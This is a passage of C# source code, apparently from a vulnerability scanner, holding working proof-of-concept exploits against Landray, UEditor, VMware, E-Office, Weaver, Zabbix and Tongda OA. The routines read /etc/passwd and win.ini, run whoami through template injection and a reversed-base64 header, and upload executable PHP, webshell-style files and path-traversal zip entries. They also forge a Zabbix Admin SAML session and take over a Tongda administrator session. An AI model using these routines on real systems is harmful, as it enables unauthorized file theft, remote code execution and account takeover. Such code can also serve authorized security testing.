        var outcome = PocOutcome.From(response.StatusCode == 200, response.StatusCode == 200 ? "Groovy 无回显命令请求已接受" : "checkScript 未返回 HTTP 200", response);
        outcome.Data["command"] = command;
        outcome.Data["payload"] = groovy;
        return outcome;
    }

    private static async Task<PocOutcome> LandrayVerifyAsync(PocExecution execution)
    {
        const string path = "/sys/ui/extend/varkind/custom.jsp";
        const string linux = "var={\"body\":{\"file\":\"file:///etc/passwd\"}}";
        const string windows = "var={\"body\":{\"file\":\"file:///c://windows/win.ini\"}}";
        var finger = await execution.SendAsync("GET", path, linux).ConfigureAwait(false);
        if (finger.StatusCode != 500 || !finger.Text.Contains("/sys/ui/extend/", StringComparison.Ordinal))
            return PocOutcome.No("custom.jsp 入口指纹不匹配", finger);
        var first = await execution.SendAsync("POST", path, linux).ConfigureAwait(false);
        var second = await execution.SendAsync("POST", path, windows).ConfigureAwait(false);
        var isLinux = first.StatusCode == 200 && execution.Match("root:.*:0:0", first.Text);
        var isWindows = second.StatusCode == 200 && second.Text.Contains("for 16-bit app support", StringComparison.Ordinal);
        var response = isLinux ? first : second;
        var outcome = PocOutcome.From(isLinux || isWindows, isLinux ? "读取到 Linux /etc/passwd" : isWindows ? "读取到 Windows win.ini" : "两种文件读取均未命中", response);
        outcome.Data["os"] = isLinux ? "linux" : isWindows ? "windows" : "";
        outcome.Data["windows_response"] = PocText.Excerpt(second.Text, 2000);
        return outcome;
    }

    private static async Task<PocOutcome> UeditorVerifyAsync(PocExecution execution)
    {
        const string path = "/ueditor/net/controller.ashx?action=catchimage";
        var first = await execution.GetAsync(path).ConfigureAwait(false);
        if (!first.Text.Contains("没有指定抓取源", StringComparison.Ordinal)) return PocOutcome.No("UEditor 入口未提示缺少抓取源", first);
        return await UeditorFetchAsync(execution, "https://www.baidu.com/img/PCtm_d9c8750bed0b3c7d089fa7d55720d6cf.png").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> UeditorFetchAsync(PocExecution execution, string imageUrl)
    {
        const string path = "/ueditor/net/controller.ashx?action=catchimage";
        var body = "source[]=" + imageUrl + "?1=1.aspx";
        var response = await execution.SendAsync("POST", path, body).ConfigureAwait(false);
        var uploaded = execution.Capture("\"url\"\\s*:\\s*\"([^\"]*)\"", response.Text);
        var matched = uploaded.Length > 0;
        var outcome = PocOutcome.From(matched, matched ? "UEditor 返回远程抓取后的 URL" : "UEditor 未返回上传 URL", response);
        outcome.Data["payload"] = body;
        if (matched) outcome.Data["webshell"] = NativeHttp.Combine(execution.Url(path), uploaded.Replace("\\/", "/"));
        return outcome;
    }

    private static async Task<PocOutcome> Vmware22954VerifyAsync(PocExecution execution)
    {
        const string command = "whoami";
        var poc = "${\"freemarker.template.utility.Execute\"?new()(\"" + command + "\")}";
        NativeHttpResponse? last = null;
        foreach (var candidate in Vmware22954Paths)
        {
            last = await execution.GetAsync(candidate + PocText.UrlEncode(poc), PocRules.Headers("Host", "localhost")).ConfigureAwait(false);
            var matched = last.StatusCode == 400 && (last.Text.Contains("Authorization context is not valid", StringComparison.Ordinal)
                || last.Text.Contains("Cannot run program", StringComparison.Ordinal) || last.Text.Contains("FreeMarker template error", StringComparison.Ordinal));
            if (!matched) continue;
            var outcome = PocOutcome.Yes("VMware SSTI 返回预期 FreeMarker 错误", last);
            outcome.Data["command"] = command;
            outcome.Data["command_output"] = VmwareCommandResult(execution, last.Text);
            outcome.Data["payload"] = last.Uri.ToString();
            return outcome;
        }
        return PocOutcome.No("全部 VMware SSTI 候选参数均未命中", last);
    }

    private static string VmwareCommandResult(PocExecution execution, string text)
    {
        var result = execution.Capture("device id: (.*), device type", text);
        if (result != "null") return result;
        return text.Contains("auth token", StringComparison.Ordinal)
            ? execution.Capture("device type: (.*), auth token", text)
            : execution.Capture("device type: (.*)and token revoke status", text);
    }

    private static async Task<PocOutcome> EOfficeVerifyAsync(PocExecution execution)
    {
        const string path = "/general/index/UploadFile.php?m=uploadPicture&uploadType=eoffice_logo&userId=";
        var response = await execution.MultipartAsync(path, [], "Filedata", "test.php", "<?php phpinfo(test);?>"u8.ToArray(),
            "image/jpeg", PocRules.Headers("Cookie", "LOGIN_LANG=cn; PHPSESSID=0acfd0a2a7858aa1b4110eca1404d348")).ConfigureAwait(false);
        var verify = await execution.GetAsync("/images/logo/logo-eoffice.php").ConfigureAwait(false);
        var matched = verify.StatusCode == 200 && verify.Text.Contains("PHP Version", StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "E-Office 上传文件可访问并执行 PHP" : "上传后的 PHP 文件未满足执行条件", verify);
        outcome.Data["upload_status"] = response.StatusCode.ToString();
        return outcome;
    }

    private static async Task<PocOutcome> WorkflowServiceVerifyAsync(PocExecution execution)
    {
        var command = Convert.ToBase64String("whoami"u8.ToArray());
        command = new string(command.Reverse().ToArray());
        var headers = PocRules.Headers("WWW-Authenticate", command, "Content-Type", "text/xml;charset=UTF-8",
            "Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "Accept-Language", "zh-CN,zh;q=0.9,en;q=0.8", "Connection", "close",
            "Cookie", "JSESSIONID=abcyPRTxFtGCX_WSXoKxx; ecology_JSessionid=abcyPRTxFtGCX_WSXoKxx; testBanCookie=test");
        var response = await execution.SendAsync("POST", "/services%20/WorkflowServiceXml", WebPayloads.WorkflowServiceXml, headers, "text/xml;charset=UTF-8").ConfigureAwait(false);
        var matched = response.Text.Contains("&error=", StringComparison.Ordinal) && response.Text.Contains("Auth=", StringComparison.Ordinal);
        var output = "";
        if (matched)
        {
            try
            {
                var encoded = Uri.UnescapeDataString(response.Text.Split("&error=")[0].Replace("Auth=", ""));
                var bytes = Convert.FromBase64String(new string(encoded.Reverse().ToArray()));
                Encoding.RegisterProvider(CodePagesEncodingProvider.Instance);
                output = Encoding.GetEncoding(936).GetString(bytes);
            }
            catch (FormatException) { matched = false; }
        }
        var outcome = PocOutcome.From(matched, matched ? "WorkflowServiceXml 返回可解码 whoami 输出" : "未获得可解码的 Auth 命令输出", response);
        outcome.Data["whoami"] = output;
        return outcome;
    }

    private static async Task<PocOutcome> WeaverCommonVerifyAsync(PocExecution execution)
    {
        const string marker = "yhsnksianksxouwyqnalifhasdnslxzhdydklosicys";
        const string fileName = "TestFile_weaver_common_ctrl_upload";
        byte[] archive;
        using (var memory = new MemoryStream())
        {
            using (var zip = new ZipArchive(memory, ZipArchiveMode.Create, true))
            {
                var entry = zip.CreateEntry("../../../" + fileName + ".txt", CompressionLevel.Optimal);
                await using var stream = entry.Open();
                await stream.WriteAsync(Encoding.ASCII.GetBytes(marker), execution.CancellationToken).ConfigureAwait(false);
            }
            archive = memory.ToArray();
        }
        var upload = await execution.MultipartAsync("weaver/weaver.common.Ctrl/.css?arg0=com.cloudstore.api.service.Service_CheckApp&arg1=validateApp",
            [], "file1", fileName + ".zip", archive, "application/zip").ConfigureAwait(false);
        var response = await execution.GetAsync("cloudstore/" + fileName + ".txt").ConfigureAwait(false);
        var matched = response.StatusCode == 200 && response.Text.Contains(marker, StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "内存 ZIP 中的路径穿越文件可访问" : "上传后的标记文件不可访问", response);
        outcome.Data["upload_status"] = upload.StatusCode.ToString();
        outcome.Data["zip_bytes"] = archive.Length.ToString();
        return outcome;
    }

    private static async Task<PocOutcome> ZabbixVerifyAsync(PocExecution execution)
    {
        var response = await execution.GetAsync().ConfigureAwait(false);
        if (response.StatusCode != 200) return PocOutcome.No("Zabbix 首页未返回 HTTP 200", response);
        var session = execution.Capture("zbx_session=([^;]+)", response.Header("Set-Cookie"));
        if (session.Length == 0) return PocOutcome.No("Set-Cookie 中不存在 zbx_session", response);
        try
        {
            var json = Encoding.UTF8.GetString(Convert.FromBase64String(Uri.UnescapeDataString(session)));
            using var document = JsonDocument.Parse(json);
            var sessionId = document.RootElement.GetProperty("sessionid").GetString() ?? "";
            var sign = document.RootElement.GetProperty("sign").GetString() ?? "";
            if (sessionId.Length == 0 || sign.Length == 0) return PocOutcome.No("zbx_session 缺少 sessionid/sign", response);
            var payload = "{\"saml_data\":{\"username_attribute\":\"Admin\"},\"sessionid\":\"" + sessionId + "\",\"sign\":\"" + sign + "\"}";
            var encoded = PocText.UrlEncode(Convert.ToBase64String(Encoding.UTF8.GetBytes(payload)));
            var outcome = PocOutcome.Yes("已保留原 sessionid/sign 并生成 Admin SAML zbx_signed_session", response);
            outcome.Data["zbx_signed_session"] = encoded;
            outcome.Data["sessionid"] = sessionId;
            outcome.Data["sign"] = sign;
            return outcome;
        }
        catch (Exception error) when (error is FormatException or JsonException or KeyNotFoundException)
        {
            return PocOutcome.No("zbx_session 解码失败：" + error.Message, response);
        }
    }

    private static string CookieHeader(NativeHttpResponse response)
    {
        var cookies = new List<string>();
        foreach (var part in response.Header("Set-Cookie").Split(','))
        {
            var cookie = part.Trim().Split(';')[0];
            if (cookie.Contains('=', StringComparison.Ordinal) && !cookie.StartsWith("expires=", StringComparison.OrdinalIgnoreCase)) cookies.Add(cookie);
        }
        return string.Join("; ", cookies);
    }

    private static async Task<(bool Matched, string Version, string Cookie, NativeHttpResponse? Response)> TongdaSessionAsync(PocExecution execution)
    {
        var v11 = await execution.GetAsync("/general/login_code.php").ConfigureAwait(false);
        var code = v11.Text.Split('{').Last().Replace("}\"}", "").Replace("\r\n", "");
        if (v11.IsSuccess && code.Length > 0)
        {
            var login = await execution.FormAsync("/logincheck_code.php", [new("CODEUID", "{" + code + "}"), new("UID", "1")]).ConfigureAwait(false);
            var cookie = CookieHeader(login);
            if (cookie.Length > 0)
            {
                var index = await execution.GetAsync("/general/index.php", PocRules.Headers("Cookie", cookie)).ConfigureAwait(false);
                if (!index.Text.Contains("用户未登录", StringComparison.Ordinal) && !index.Text.Contains("重新登录", StringComparison.Ordinal))
                    return (true, "11", cookie, index);
            }
        }
        var start = await execution.GetAsync("/ispirit/login_code.php").ConfigureAwait(false);
        try
        {
            using var json = JsonDocument.Parse(start.Text);
            var codeUid = json.RootElement.GetProperty("codeuid").GetString() ?? "";
            var scan = await execution.FormAsync("/general/login_code_scan.php",
                [new("codeuid", codeUid), new("uid", "1"), new("source", "pc"), new("type", "confirm"), new("username", "admin")]).ConfigureAwait(false);
            using var scanJson = JsonDocument.Parse(scan.Text);
            var status = scanJson.RootElement.GetProperty("status");
            if ((status.ValueKind == JsonValueKind.String ? status.GetString() : status.ToString()) == "1")
            {
                var check = await execution.GetAsync("/ispirit/login_code_check.php?codeuid=" + PocText.UrlEncode(codeUid)).ConfigureAwait(false);
                var cookie = CookieHeader(check);
                if (cookie.Length > 0)
                {
                    var index = await execution.GetAsync("/general/index.php", PocRules.Headers("Cookie", cookie)).ConfigureAwait(false);
                    if (!index.Text.Contains("用户未登录", StringComparison.Ordinal) && !index.Text.Contains("重新登录", StringComparison.Ordinal))
                        return (true, "2017", cookie, index);
                }
            }
        }
        catch (JsonException) { }
        return (false, "", "", start);
    }

    private static async Task<PocOutcome> TongdaFakeVerifyAsync(PocExecution execution)
    {
        var session = await TongdaSessionAsync(execution).ConfigureAwait(false);
        var outcome = PocOutcome.From(session.Matched, session.Matched ? "取得通达 OA 管理员会话" : "V11/2017 均未取得有效管理员会话", session.Response);
        outcome.Data["version"] = session.Version;
        outcome.Data["sessions"] = session.Cookie;
        return outcome;
    }
}
